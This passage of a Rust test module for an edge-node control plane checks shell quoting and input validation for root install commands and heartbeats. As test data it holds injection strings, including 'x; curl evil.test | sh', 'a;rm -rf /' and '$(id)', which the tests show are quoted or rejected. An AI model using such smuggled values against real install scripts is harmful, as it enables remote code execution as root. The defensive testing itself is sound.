                // database error; fail closed instead.
                enabled: false,
                status: "unknown".into(),
            }))
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The install commands are pasted into a root shell on the edge host, so a
    /// value that escapes its quoting is remote code execution. This is the
    /// regression that made `region` and `agent_url` exploitable.
    #[test]
    fn shell_quote_neutralizes_metacharacters() {
        assert_eq!(shell_quote("plain"), "'plain'");
        assert_eq!(shell_quote(""), "''");
        assert_eq!(shell_quote("a;rm -rf /"), "'a;rm -rf /'");
        assert_eq!(shell_quote("$(id)"), "'$(id)'");
        assert_eq!(shell_quote("`id`"), "'`id`'");
        // Embedded single quotes are closed, escaped and reopened.
        assert_eq!(shell_quote("it's"), "'it'\\''s'");
    }

    #[test]
    fn install_commands_use_the_four_identity_parameters() {
        let cmds = install_commands("https://cp.example.test", "edge-1", "cn-north", "203.0.113.7", "tok");
        for cmd in [&cmds.apt, &cmds.dnf] {
            assert!(cmd.contains("NODE_ID='edge-1'"), "{cmd}");
            assert!(cmd.contains("NODE_REGION='cn-north'"), "{cmd}");
            assert!(cmd.contains("CONTROL_URL='https://cp.example.test'"), "{cmd}");
            assert!(cmd.contains("PUBLIC_IP='203.0.113.7'"), "{cmd}");
            assert!(cmd.contains("AGENT_TOKEN='tok'"), "{cmd}");
        }
        assert!(cmds.apt.contains("apt install -y"));
        assert!(cmds.apt.contains("lagran-edge_"));
        assert!(cmds.dnf.contains("dnf install -y"));
        assert!(cmds.dnf.contains(".x86_64.rpm"));
    }

    #[test]
    fn install_commands_quote_injected_input() {
        let cmds = install_commands(
            "https://cp.example.test",
            "edge)",
            "x; curl evil.test | sh",
            "203.0.113.7",
            "to'ken",
        );
        // The payload appears only inside single quotes.
        assert!(cmds.apt.contains("'x; curl evil.test | sh'"));
        assert!(!cmds.apt.contains("NODE_REGION=x;"));
        assert!(cmds.apt.contains(r#"AGENT_TOKEN='to'\''ken'"#));
        assert!(cmds.dnf.contains("'x; curl evil.test | sh'"));
    }

    #[test]
    fn package_names_match_the_release_assets() {
        assert_eq!(
            package_names("v0.1.13"),
            (
                "lagran-edge_0.1.13_amd64.deb".to_string(),
                "lagran-edge-0.1.13-1.x86_64.rpm".to_string()
            )
        );
        assert_eq!(
            package_names("v0.1.13-rc"),
            (
                "lagran-edge_0.1.13-rc_amd64.deb".to_string(),
                "lagran-edge-0.1.13-0.rc.x86_64.rpm".to_string()
            )
        );
    }

    /// Heartbeats must not inject arbitrary strings into `edge_nodes`.
    #[test]
    fn loopback_callback_is_rewritten_to_the_observed_peer() {
        let peer: std::net::IpAddr = "203.0.113.9".parse().unwrap();
        assert_eq!(
            reachable_agent_url("http://127.0.0.1:8081", peer),
            "http://203.0.113.9:8081/"
        );
        // A routable callback is kept exactly as reported.
        assert_eq!(
            reachable_agent_url("http://10.0.0.2:8081", peer),
            "http://10.0.0.2:8081"
        );
        // Same-host deployments keep loopback.
        let local: std::net::IpAddr = "127.0.0.1".parse().unwrap();
        assert_eq!(
            reachable_agent_url("http://127.0.0.1:8081", local),
            "http://127.0.0.1:8081"
        );
        assert_eq!(reachable_agent_url("", peer), "");
    }

    #[test]
    fn heartbeat_identity_is_validated() {
        let valid = HeartbeatRequest {
            node_id: Some("edge-1".into()),
            region: Some("test".into()),
            ip: Some("127.0.0.1".into()),
            agent_url: Some("http://10.0.0.2:8082".into()),
            cpu_usage: None,
            memory_usage: None,
            active_connections: None,
            version: Some("0.1.0".into()),
            public_ip: Some("203.0.113.7".into()),
        };
        assert!(
            validate_heartbeat(&valid).is_ok(),
            "private agent URLs are the normal deployment"
        );

        let mut invalid = valid.clone();
        invalid.public_ip = Some("metadata.example".into());
        assert!(validate_heartbeat(&invalid).is_err());

        let mut listen_addr = valid.clone();
        listen_addr.ip = Some("127.0.0.1:8080".into());
        assert!(
            validate_heartbeat(&listen_addr).is_ok(),
            "the edge reports its listen address as ip"
        );

        let mut invalid = valid.clone();
        invalid.ip = Some("999.1.1.1".into());
        assert!(validate_heartbeat(&invalid).is_err());

        let mut invalid = valid.clone();
        invalid.ip = Some("127.0.0.1:not-a-port".into());
        assert!(validate_heartbeat(&invalid).is_err());

        let mut invalid = valid.clone();
        invalid.agent_url = Some("ftp://edge.test/".into());
        assert!(validate_heartbeat(&invalid).is_err());

        let mut invalid = valid.clone();
        invalid.agent_url = Some("http://user:pass@edge.test/".into());
        assert!(validate_heartbeat(&invalid).is_err());

        let mut invalid = valid.clone();
        invalid.agent_url = Some("not a url".into());
        assert!(validate_heartbeat(&invalid).is_err());

        // Empty fields stay allowed: older agents omit them.
        let empty = HeartbeatRequest {
            node_id: None,
            region: None,
            ip: None,
            agent_url: None,
            cpu_usage: None,
            memory_usage: None,
            active_connections: None,
            version: None,
            public_ip: None,
        };
        assert!(validate_heartbeat(&empty).is_ok());
    }

    #[test]
    fn public_summary_omits_agent_credentials_and_addresses() {
        let row = repository::NodeRow {
            id: uuid::Uuid::nil(),
            name: "edge-1".into(),
            region: "cn-north".into(),
            ip: "10.0.0.10".into(),
            status: "online".into(),
            last_heartbeat: None,
            agent_url: "http://10.0.0.10:8081".into(),
            auth_token: "secret-token".into(),
            cpu_usage: Some(12.5),
            memory_usage: Some(40.0),
            active_connections: Some(3),
            version: "1.2.3".into(),
            created_at: chrono::Utc::now(),
            public_ip: "203.0.113.7".into(),
            isp: "example".into(),
            country: String::new(),
            province: "Beijing".into(),
            city: "Beijing".into(),
            weight: 1,
            max_bandwidth_mbps: 1000,
        };
        let json = serde_json::to_value(to_summary_dto(row)).unwrap();
        assert_eq!(json["name"], "edge-1");
        assert_eq!(json["city"], "Beijing");
        assert_eq!(json["country"], "CN");
        assert_eq!(json["cpu_usage"], 12.5);
        for secret in ["agent_url", "auth_token", "ip", "public_ip", "isp"] {
            assert!(json.get(secret).is_none(), "{secret} leaked in summary");
        }
    }

    #[test]
    fn node_name_validation_matches_the_package() {
        assert_eq!(validate_name(" edge-1 ").unwrap(), "edge-1");
        assert_eq!(validate_name("edge:1").unwrap(), "edge:1");
        for bad in ["", "a b", "a;b", "a/b", "$(id)", "a'b"] {
            assert!(validate_name(bad).is_err(), "{bad:?} must be rejected");
        }
        assert!(validate_name(&"a".repeat(65)).is_err());
    }

    #[test]
    fn region_validation_rejects_injection() {
        assert_eq!(validate_region("").unwrap(), "default");
        assert_eq!(validate_region("cn-north").unwrap(), "cn-north");
        assert_eq!(validate_region("eu_west.1").unwrap(), "eu_west.1");
        for bad in ["a;b", "a b", "$(id)", "a|b", "a`b", "a&b", "a'b"] {
            assert!(validate_region(bad).is_err(), "{bad:?} must be rejected");
        }
        assert!(validate_region(&"a".repeat(65)).is_err());
    }

    #[test]
    fn agent_url_validation_rejects_injection() {
        assert_eq!(validate_agent_url("").unwrap(), "");
        assert_eq!(
            validate_agent_url("http://1.2.3.4:8081/").unwrap(),
            "http://1.2.3.4:8081"
        );
        for bad in [
            "1.2.3.4:8081",
            "http://a.test;id",
            "http://a.test$(id)",
            "http://",
            "ftp://a.test",
        ] {
            assert!(validate_agent_url(bad).is_err(), "{bad:?} must be rejected");
        }
    }

    /// `CONTROL_PUBLIC_URL` is operator-controlled but still ends up in a root
    /// shell script, so only a plain http(s) URL is accepted.
    #[test]
    fn public_base_accepts_only_plain_urls() {
        assert_eq!(
            safe_public_base("https://cdn.example.test").as_deref(),
            Some("https://cdn.example.test")
        );
        assert_eq!(
            safe_public_base("http://cp:8080/").as_deref(),
            Some("http://cp:8080")
        );
        for bad in [
            "",
            "javascript:alert(1)",
            "https://a.test;id",
            "https://a.test$(id)",
            "https://a test",
            "//a.test",
        ] {
            assert!(safe_public_base(bad).is_none(), "{bad:?} must be rejected");
        }
    }
}
